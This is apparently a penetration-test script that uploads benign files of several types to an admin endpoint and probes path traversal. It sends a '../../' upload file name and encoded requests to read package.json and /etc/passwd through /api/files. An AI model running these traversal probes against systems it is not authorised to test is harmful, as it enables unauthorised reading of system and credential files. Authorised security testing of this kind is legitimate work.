#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase15b: admin/upload file-type and path handling probes with benign files (admin token)."""
import json, os, sys, time, base64
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
from bbr_client import send, jbody
P = "http://127.0.0.1:7897"
T = open(os.path.join(HERE, "admin_token.txt"), encoding="utf-8").read().strip()
PNG = base64.b64decode("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==")
out = []
def call(tag, method, path, files=None, token=T, body=None, timeout=40, gap=1.3):
    r = send(method, path, token=token, json_body=body, files=files, proxy=P, timeout=timeout)
    j = jbody(r, 3000)
    rec = {"tag": tag, "method": method, "path": path, "status": r.get("status"), "ms": r.get("ms"), "body": j}
    out.append(rec)
    print(tag, r.get("status"), json.dumps(j, ensure_ascii=False)[:400], flush=True)
    if gap: time.sleep(gap)
    return r, j

cases = [
    ("upload_png", "q7m2x9kd.png", "image/png", PNG),
    ("upload_js", "k4v8n2pz.js", "application/javascript", b"console.log('q7k2');"),
    ("upload_html", "h9t3w7bc.html", "text/html", b"<!doctype html><title>q7</title><p>q7k2</p>"),
    ("upload_svg", "r5y8m2qx.svg", "image/svg+xml", b"<svg xmlns='http://www.w3.org/2000/svg'></svg>"),
    ("upload_txt", "d3n7k9fv.txt", "text/plain", b"q7k2 test\n"),
    ("upload_noext", "m6x2p9wr", "application/octet-stream", b"q7k2\n"),
    ("upload_traversal", "../../z8q4m2vt.txt", "text/plain", b"q7k2\n"),
]
names = {}
for tag, fn, ct, data in cases:
    r, j = call(tag, "POST", "/api/admin/upload", files=[("file", fn, ct, data)])
    d = (j or {}).get("data") or {}
    names[tag] = d
    time.sleep(0.2)
    # try candidate GET urls
    for key in ("filename", "path", "url"):
        v = d.get(key)
        if isinstance(v, str) and v:
            if v.startswith("http") or v.startswith("/"):
                u = v
            elif key == "filename":
                u = "/api/files/" + v
            else:
                continue
            rr = send("GET", u, proxy=P, timeout=25)
            hd = {k: v2 for k, v2 in (rr.get("headers") or {}).items() if k.lower() in ("content-type", "content-disposition", "x-content-type-options", "content-length")}
            out.append({"tag": tag + "_get_" + key, "url": u, "status": rr.get("status"), "headers": hd, "preview": (rr.get("body") or b"")[:80].decode("utf-8", "replace")})
            print("  GET", u, rr.get("status"), hd, (rr.get("body") or b"")[:40], flush=True)
            time.sleep(1.0)

# traversal reads via /api/files
for tag, p in [
    ("files_trav_enc", "/api/files/..%2f..%2fpackage.json"),
    ("files_trav_mix", "/api/files/....//....//package.json"),
    ("files_trav_abs", "/api/files/%2fetc%2fpasswd"),
]:
    r, j = call(tag, "GET", p, token=None, timeout=25)

json.dump(out, open(os.path.join(HERE, "evidence", "p15_admin_upload.json"), "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved")
